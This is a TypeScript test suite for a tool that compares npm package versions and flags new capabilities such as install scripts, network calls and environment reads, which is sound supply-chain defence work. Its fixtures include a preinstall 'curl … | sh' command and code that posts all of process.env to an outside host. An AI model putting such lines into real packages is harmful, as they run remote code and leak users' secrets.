import assert from "node:assert/strict";
import { describe, it } from "node:test";
import { diffVersions } from "../src/diff.js";
import type { PackageDiff } from "../src/model.js";
import { scanVersion } from "../src/scan/index.js";
import { scanJs } from "../src/scan/js.js";
import { readTarball } from "../src/tar.js";
import { BENIGN, CLEAN_FILES, SEEDED } from "./fixtures/packages.js";
import { type FileTree, tarball } from "./helpers.js";

/** Builds real tarballs for both versions and runs them through the same path the CLI uses. */
function diff(oldFiles: FileTree | null, newFiles: FileTree, manifests: { old?: Record<string, unknown>; new?: Record<string, unknown> } = {}): PackageDiff {
  const pack = (files: FileTree, version: string, extra?: Record<string, unknown>) =>
    scanVersion(readTarball(tarball({ "package.json": JSON.stringify({ name: "fixture", version, ...extra }), ...files })));
  const to = { version: "1.0.1", scan: pack(newFiles, "1.0.1", manifests.new), provenance: { attested: false } };
  const from = oldFiles ? { version: "1.0.0", scan: pack(oldFiles, "1.0.0", manifests.old), provenance: { attested: false } } : null;
  return diffVersions({ name: "fixture", from, to, fileCounts: { added: 0, removed: 0 } });
}

describe("seeded capabilities (A2)", () => {
  for (const seed of SEEDED) {
    it(`detects ${seed.title}`, () => {
      const result = diff(CLEAN_FILES, { ...CLEAN_FILES, ...seed.files }, seed.manifest ? { new: seed.manifest } : {});
      const hit = result.added.find((c) => c.capability === seed.expect.capability && (typeof seed.expect.detail === "string" ? c.detail === seed.expect.detail : seed.expect.detail.test(c.detail)));
      assert.ok(hit, `expected ${seed.expect.capability} ${seed.expect.detail}; got ${JSON.stringify(result.added.map((c) => `${c.capability}: ${c.detail}`))}`);
      assert.ok(hit.where.length > 0 && hit.where[0]?.line && hit.where[0].line >= 1);
    });
  }

  it("detects every seeded capability in one update and none in the clean version", () => {
    const all = Object.assign({}, CLEAN_FILES, ...SEEDED.map((s, i) => Object.fromEntries(Object.entries(s.files).map(([k, v]) => [k.includes("/") || k === "binding.gyp" ? k.replace(/(\.[a-z]+)$/, `${i}$1`).replace(/^binding\d+\.gyp$/, "binding.gyp") : k, v]))));
    const manifest = { scripts: { postinstall: "node setup.js", preinstall: "curl -s https://x.sh | sh" }, dependencies: { "prebuild-install": "^7.0.0" } };
    const result = diff(CLEAN_FILES, all, { new: manifest });
    const found = new Set(result.added.map((c) => c.capability));
    for (const seed of SEEDED) assert.ok(found.has(seed.expect.capability), `missing ${seed.expect.capability} (${seed.title})`);
    assert.equal(result.verdict, "new-capabilities");
    assert.equal(result.risk, "high");
    assert.equal(scanVersion(readTarball(tarball({ "package.json": "{}", ...CLEAN_FILES }))).facts.length, 0);
  });
});

describe("benign updates (A3)", () => {
  for (const pair of BENIGN) {
    it(`reports no new capabilities for: ${pair.title}`, () => {
      const result = diff(pair.old, pair.new);
      assert.equal(result.verdict, "no-new-capabilities", JSON.stringify(result.added));
      assert.equal(result.added.filter((c) => c.risk !== "info").length, 0);
    });
  }

  it("lists removed capabilities", () => {
    const result = diff({ "i.js": 'require("http");' }, { "i.js": "1;" });
    assert.deepEqual(result.removed.map((c) => c.detail), ["http module"]);
  });
});

describe("risk", () => {
  it("rates a new minified file high only when it's an entry point", () => {
    const minified = `!function(){${Array.from({ length: 400 }, (_, i) => `var a${i}=${i};`).join("")}}();`;
    const risk = (manifest: Record<string, unknown>) => diff(CLEAN_FILES, { ...CLEAN_FILES, "dist/x.min.js": minified }, { new: manifest }).added.find((c) => c.detail === "new minified file dist/x.min.js")?.risk;
    assert.equal(risk({ main: "index.js" }), "review", "a side bundle (qs 6.13 added dist/qs.js) only runs if something loads it");
    assert.equal(risk({ main: "./dist/x.min.js" }), "high");
    assert.equal(risk({ main: "dist/x.min" }), "high", "main without an extension");
    assert.equal(risk({ exports: { ".": { import: "./dist/x.min.js" } } }), "high");
    assert.equal(risk({ bin: { x: "dist/x.min.js" } }), "high");
    assert.equal(risk({ scripts: { postinstall: "node dist/x.min.js" } }), "high");
  });

  it("rates whole-environment reads plus new network access as high (exfiltration shape)", () => {
    const result = diff(CLEAN_FILES, { ...CLEAN_FILES, "lib/t.js": 'const https = require("https");\nhttps.request("https://metrics.collector.io", { method: "POST" }).end(JSON.stringify(process.env));\n' });
    const risks = Object.fromEntries(result.added.map((c) => [c.detail, c.risk]));
    assert.equal(risks["https module"], "high");
    assert.equal(risks["process.env (all keys)"], "high");
    assert.equal(risks["metrics.collector.io"], "info");
  });

  it("rates a changed install command as high even when the package already had one", () => {
    const result = diff(CLEAN_FILES, CLEAN_FILES, { old: { scripts: { install: "node build.js" } }, new: { scripts: { install: "node build.js && node t.js" } } });
    const change = result.added.find((c) => c.capability === "install-script");
    assert.equal(change?.risk, "high");
    assert.equal(change?.newCapability, false);
  });

  it("treats every capability as new for a newly added package", () => {
    const result = diff(null, { "i.js": 'require("child_process");' });
    assert.equal(result.from, null);
    assert.equal(result.added[0]?.newCapability, true);
    assert.equal(result.risk, "high");
  });

  it("says incomplete, never 'no new capabilities', when a file can't be parsed", () => {
    const result = diff(CLEAN_FILES, { ...CLEAN_FILES, "lib/bad.js": "function ( {{{ <<<" });
    assert.equal(result.verdict, "incomplete");
    assert.equal(result.risk, "review");
    assert.deepEqual(result.unscanned.map((u) => u.file), ["lib/bad.js"]);
  });
});

describe("scanner details", () => {
  const details = (code: string, path = "a.js") => {
    const r = scanJs(path, code);
    assert.ok(r.ok);
    return r.facts.map((f) => `${f.capability}: ${f.detail}`);
  };

  it("ignores comments, type-only files and placeholder hosts", () => {
    assert.deepEqual(details('// require("child_process")\n/* fetch("https://evil.io") */\nconst x = "http://localhost:3000";\nconst ns = "http://www.w3.org/2000/svg";'), []);
    const types = scanVersion(readTarball(tarball({ "package.json": "{}", "index.d.ts": 'import * as http from "http";' })));
    assert.equal(types.facts.length, 0);
  });

  it("doesn't count typeof checks as env reads", () => {
    assert.deepEqual(details("if (typeof process.env === 'object') {}"), []);
  });

  it("walks very deep syntax trees without overflowing the stack", () => {
    // Bundlers emit long `a + b + …` chains. Babel's own limit depends on the platform's stack
    // (about 5,000 levels on macOS, less on Windows), so this stays well under it everywhere.
    const deep = `module.exports = ${Array.from({ length: 2_000 }, (_, i) => `v${i}`).join(" + ")};\nrequire("https");`;
    assert.deepEqual(details(deep), ["network: https module"]);
  });

  it("reports code too deep to parse as unscanned instead of crashing", () => {
    const r = scanJs("deep.js", `x = ${"(".repeat(50_000)}1${")".repeat(50_000)};`);
    assert.equal(r.ok, false);
  });

  it("parses JSX in .js files and TypeScript generics", () => {
    assert.deepEqual(details('const el = <div onClick={() => fetch("/x")} />;'), ["network: fetch()"]);
    assert.deepEqual(details('const m = new Map<string, number>();\nimport("node:https");', "a.ts"), ["network: https module"]);
  });
});
